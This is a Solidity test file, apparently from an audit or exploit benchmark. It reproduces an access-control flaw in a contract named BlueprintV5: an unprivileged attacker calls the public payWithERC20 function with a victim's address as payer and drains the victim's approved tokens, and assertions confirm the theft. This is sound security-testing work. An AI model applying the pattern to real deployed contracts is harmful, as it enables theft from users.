// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        // Admin enables mockToken as a payment token with a normal agent-creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves BlueprintV5 as normal protocol setup.
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Unprivileged attacker calls public payWithERC20 with victim as fromAddress.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 500e18, "victim not drained");
        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 500e18, "attacker not enriched");
    }
}
